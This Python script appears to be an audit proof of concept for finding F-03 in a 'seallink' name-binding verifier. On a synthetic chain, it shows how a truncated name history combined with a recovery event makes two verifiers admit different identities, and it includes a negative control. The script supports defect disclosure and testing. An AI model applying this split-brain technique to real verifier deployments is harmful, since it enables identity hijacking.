#!/usr/bin/env python3
"""PoC for F-03 (NEW-S3-02, Class I BLOCKER):
0x0c recovery intercept of pending_reb (0x13 B_1 -> B_2) skips B_2 history
completeness, causing permanent two-identity split-brain (ADMIT id/b3 vs ADMIT id/b4).

Root cause:
  tools/seallink_verifier.py:7258-7270, 7492-7506
  When pending_reb (0x13 B_1 -> B_2, maturity 749750) is active and a 0x0c
  recovery event arrives at H = 749200 < 749750, verify_origin_and_status clears
  pending_reb = None without checking _binding_history_ok_until(b2_nrec, H) or
  b2_ni["unavail_hs"].
  - Verifier A (full id/b2 history) observes B_2's 0x10 cancel at 748800,
    promotes B_3 via 0x13(B_1 -> B_3) at 749044, activates B_3 at 749050,
    honors B_3's 0x10 cancel of 0x0c(B_4) at 749250 -> ADMIT id/b3.
  - Verifier B (id/b2 truncated at first_error_height=748790) misses B_2's 0x10
    at 748800, keeps pending_reb = B_2 across 748900 (ignoring 0x13(B_1 -> B_3)),
    silently clears pending_reb on 0x0c(B_4) at 749200 without failing closed,
    ignores B_3's 0x10 cancel (active is still B_1), and promotes B_4 -> ADMIT id/b4.

Negative control:
  Without the 0x0c intercept at 749200, Verifier B with the exact same id/b2
  truncation at first_error_height=748790 reaches pending_reb maturity and
  fails closed with ORIGIN_STATUS_INCOMPLETE.
"""
import copy
import hashlib
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = sv.make_segwit_input("0" * 64, 0, sighash=0x01)["witness"][0]


def _h32(tag: str) -> str:
    return hashlib.sha256(f"f03:{tag}".encode()).hexdigest()


def _bh(h: int) -> str:
    return _h32(f"bh-{h}")


def _kp(tag: str) -> dict:
    sk = sl.deterministic_privkey(f"f03:{tag}")
    pk33 = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": pk33}
    p2wpkh_spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": xonly,
        "owner_pol": owner_pol,
        "p2wpkh_spk": p2wpkh_spk,
    }


def _make_chain(tip_h: int = 750000, now: int = 1800000000) -> dict:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("default-funder")
    fund_txid = _h32("default-fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2500),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "inputs": [],
                "outputs": {
                    "0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 100000}
                },
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _clean_ch(ch: dict) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def _w_input(ch: dict, prev_txid=None, prev_vout: int = 0, key_info=None) -> dict:
    if prev_txid is None:
        prev_txid, key_info = ch["_fund_txid"], ch["_fund_k"]
    pout = ch["txs"][prev_txid]["outputs"][str(prev_vout)]
    return sv.make_segwit_input(
        prev_txid,
        prev_vout,
        witness_extra=[key_info["pk33"]],
        prevout_script_pubkey_hex=pout["script_pubkey_hex"],
    )


def _add_tx(ch: dict, txid: str, h: int, outputs: dict, inputs=None, opreturn_hex=None, version: int = 2) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "confirmed_height": h,
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
        "version": version,
    }


def _add_name(ch: dict, name: str, reg: dict, owner_pol: dict, val_dict: dict, first_h: int = 748000, upd_h: int = 748100, extra_updates=None) -> dict:
    rec = sv.make_name_history(
        name, reg, owner_pol, val_dict, first_height=first_h, update_height=upd_h, extra_updates=extra_updates
    )
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def main() -> None:
    ki_o, ki_cred = _kp("oi-o"), _kp("oi-cred")
    kd, ka = _kp("disp"), _kp("arb")
    kb1, kb2, kb3, kb4 = _kp("b1"), _kp("b2"), _kp("b3"), _kp("b4")
    k_bs, k_ss = _kp("bs"), _kp("ss")

    iss_reg = {"txid": _h32("oi-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {
        "name": "id/reg",
        "owner_policy": ki_o["owner_pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]},
    }
    b1_reg = {"txid": _h32("b1-fu"), "vout": 0}
    b2_reg = {"txid": _h32("b2-fu"), "vout": 0}
    b3_reg = {"txid": _h32("b3-fu"), "vout": 0}
    b4_reg = {"txid": _h32("b4-fu"), "vout": 0}

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk, vac_ws = sl.compile_script_policy(vac_pol)
    vac_spk_h = vac_spk.hex()

    ch_full = _make_chain(tip_h=750000)
    _add_name(ch_full, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}})
    bs2, ss2, rs2 = _h32("bs"), _h32("ss"), _h32("rs")
    _add_tx(ch_full, bs2, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch_full, ss2, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch_full, rs2, 748200, {"0": {"script_pubkey_hex": vac_spk_h, "value_sat": 1000}})

    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bs2, "vout": 0},
        "claims": {"intended_name": "id/b1", "intended_owner_policy": kb1["owner_pol"]},
        "genesis": GENESIS,
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rs2, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32("req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": ss2, "vout": 0},
        "subject_initial_key": kb1["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = _h32("atx")
    _add_tx(ch_full, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    b1 = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/b1",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb1["owner_pol"],
        "registration": b1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1)
    b1_tx = _h32("btx")
    ch_full["txs"][bs2]["outputs"]["0"]["spent_by_txid"] = b1_tx
    _add_tx(
        ch_full,
        b1_tx,
        748500,
        {},
        inputs=[_w_input(ch_full, bs2, 0, key_info=k_bs)],
        opreturn_hex=sl.encode_opreturn(0x0C, b1_id, reg_txid_hex=b1_reg["txid"], reg_vout=0).hex(),
    )

    # 1. B_1 opens 0x13(B_1 -> B_2, D=1000) at 748750 (deadline 749750); B_2 cancels via 0x10 at 748800.
    off2_tx = _h32("off2")
    b2 = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": off2_tx, "vout": 1},
        "delay_blocks": 1000,
        "genesis": GENESIS,
        "name": "id/b2",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb2["owner_pol"],
        "registration": b2_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2)
    tx13_2 = _h32("tx13-2")
    f13_2 = sl.encode_opreturn(0x13, b2_id, b2_reg_txid_hex=b2_reg["txid"], b2_reg_vout=0, delay_blocks=1000).hex()
    b2_can_tx = _h32("b2-can")

    # 2. B_1 opens 0x13(B_1 -> B_3, D=144) at 748900 -> promotes B_3 at 749044, Step-3 activates at 749050.
    off3_tx = _h32("off3")
    b3 = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": off3_tx, "vout": 1},
        "delay_blocks": 144,
        "genesis": GENESIS,
        "name": "id/b3",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb3["owner_pol"],
        "registration": b3_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b3_id = sl.object_id(b3)
    tx13_3 = _h32("tx13-3")
    f13_3 = sl.encode_opreturn(0x13, b3_id, b2_reg_txid_hex=b3_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()

    # 3. 0x0c(B_4, D=144) opens at 749200 (< 749750); B_3 cancels 0x0c(B_4) via 0x10 at 749250.
    b4 = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/b4",
        "network": "main",
        "next_recovery_policy": vac_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": kb4["owner_pol"],
        "registration": b4_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b4_id = sl.object_id(b4)
    rec4_tx = _h32("rec4")
    ch_full["txs"][rs2]["outputs"]["0"]["spent_by_txid"] = rec4_tx
    _add_tx(
        ch_full,
        rec4_tx,
        749200,
        {"1": {"script_pubkey_hex": vac_spk_h, "value_sat": 1000}},
        inputs=[{"prev_txid": rs2, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0C, b4_id, reg_txid_hex=b4_reg["txid"], reg_vout=0).hex(),
    )

    _add_name(
        ch_full,
        "id/b1",
        b1_reg,
        kb1["owner_pol"],
        {"link": {"origin": oid}},
        first_h=748400,
        upd_h=748600,
        extra_updates=[
            {"txid": tx13_2, "confirmed_height": 748750, "value": {}, "opreturn_hex": f13_2},
            {"txid": tx13_3, "confirmed_height": 748900, "value": {}, "opreturn_hex": f13_3},
        ],
    )
    b2_rec = _add_name(
        ch_full,
        "id/b2",
        b2_reg,
        kb2["owner_pol"],
        {},
        first_h=748600,
        upd_h=748650,
        extra_updates=[
            {"txid": off2_tx, "confirmed_height": 748700, "value": {}},
            {"txid": b2_can_tx, "confirmed_height": 748800, "value": {}, "opreturn_hex": sl.encode_opreturn(0x10, b2_id).hex()},
        ],
    )
    _add_tx(ch_full, b2_rec["updates"][1]["txid"], 748650, {"0": {"script_pubkey_hex": kb2["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(
        ch_full,
        off2_tx,
        748700,
        {"1": {"script_pubkey_hex": kb2["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch_full, b2_rec["updates"][1]["txid"], 0, key_info=kb2)],
        version=0x7100,
    )
    _add_tx(
        ch_full,
        tx13_2,
        748750,
        {},
        inputs=[_w_input(ch_full), _w_input(ch_full, off2_tx, 1, key_info=kb2)],
        opreturn_hex=f13_2,
        version=0x7100,
    )

    b3_rec = _add_name(
        ch_full,
        "id/b3",
        b3_reg,
        kb3["owner_pol"],
        {},
        first_h=748800,
        upd_h=748820,
        extra_updates=[
            {"txid": off3_tx, "confirmed_height": 748850, "value": {}},
            {"txid": _h32("b3-s3"), "confirmed_height": 749050, "value": {"link": {"origin": oid}}},
            {"txid": _h32("b3-c4"), "confirmed_height": 749250, "value": {"link": {"origin": oid}}, "opreturn_hex": sl.encode_opreturn(0x10, b4_id).hex()},
        ],
    )
    _add_tx(ch_full, b3_rec["updates"][1]["txid"], 748820, {"0": {"script_pubkey_hex": kb3["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(
        ch_full,
        off3_tx,
        748850,
        {"1": {"script_pubkey_hex": kb3["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch_full, b3_rec["updates"][1]["txid"], 0, key_info=kb3)],
        version=0x7100,
    )
    _add_tx(
        ch_full,
        tx13_3,
        748900,
        {},
        inputs=[_w_input(ch_full), _w_input(ch_full, off3_tx, 1, key_info=kb3)],
        opreturn_hex=f13_3,
        version=0x7100,
    )

    _add_name(ch_full, "id/b4", b4_reg, kb4["owner_pol"], {"link": {"origin": oid}}, first_h=749100, upd_h=749400)

    ob = {
        "name_binding": b1,
        "name_binding_txid": b1_tx,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "voluntary_rebind_bindings": [b2, b3],
        "recovery_bindings": [b4],
    }
    v = sv.Tier1Verifier(
        operator_min_depth=6,
        trusted_origin_issuer_pins=[iss_pin],
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    # Verifier A (full id/b2 history) -> ADMIT id/b3
    st_a, err_a = v.verify_origin_and_status(ob, _clean_ch(ch_full))
    print(f"Verifier A (full id/b2): err={err_a}, active={st_a['binding']['name'] if st_a else None}")
    assert err_a is None and st_a["binding"]["name"] == "id/b3"

    # EXPLOIT — Verifier B (id/b2 truncated at first_error_height=748790) -> ADMIT id/b4 (SPLIT-BRAIN!)
    ch_trunc = copy.deepcopy(ch_full)
    ch_trunc["names"]["id/b2"]["updates"] = ch_trunc["names"]["id/b2"]["updates"][:-1]
    ch_trunc["names"]["id/b2"]["history_truncated"] = True
    ch_trunc["names"]["id/b2"]["first_error_height"] = 748790
    st_b, err_b = v.verify_origin_and_status(ob, _clean_ch(ch_trunc))
    print(f"EXPLOIT Verifier B (id/b2 truncated@748790 + 0x0c intercept): err={err_b}, active={st_b['binding']['name'] if st_b else None}")
    assert err_b is None and st_b["binding"]["name"] == "id/b4"
    assert st_a["binding"]["name"] != st_b["binding"]["name"]

    # NEGATIVE CONTROL: Same id/b2 truncation at 748790 WITHOUT 0x0c intercept fails closed (ORIGIN_STATUS_INCOMPLETE)
    ch_neg = copy.deepcopy(ch_trunc)
    ch_neg["txs"][rs2]["outputs"]["0"].pop("spent_by_txid", None)
    ch_neg["txs"].pop(rec4_tx, None)
    ob_neg = {k: val for k, val in ob.items() if k != "recovery_bindings"}
    st_neg, err_neg = v.verify_origin_and_status(ob_neg, _clean_ch(ch_neg))
    print(f"NEG_CTRL Verifier B (same id/b2 truncation@748790, NO 0x0c intercept): err={err_neg}, state={st_neg}")
    assert err_neg == "ORIGIN_STATUS_INCOMPLETE" and st_neg is None

    print("PASS: poc_03_rebind_intercept_splitbrain")


if __name__ == "__main__":
    main()
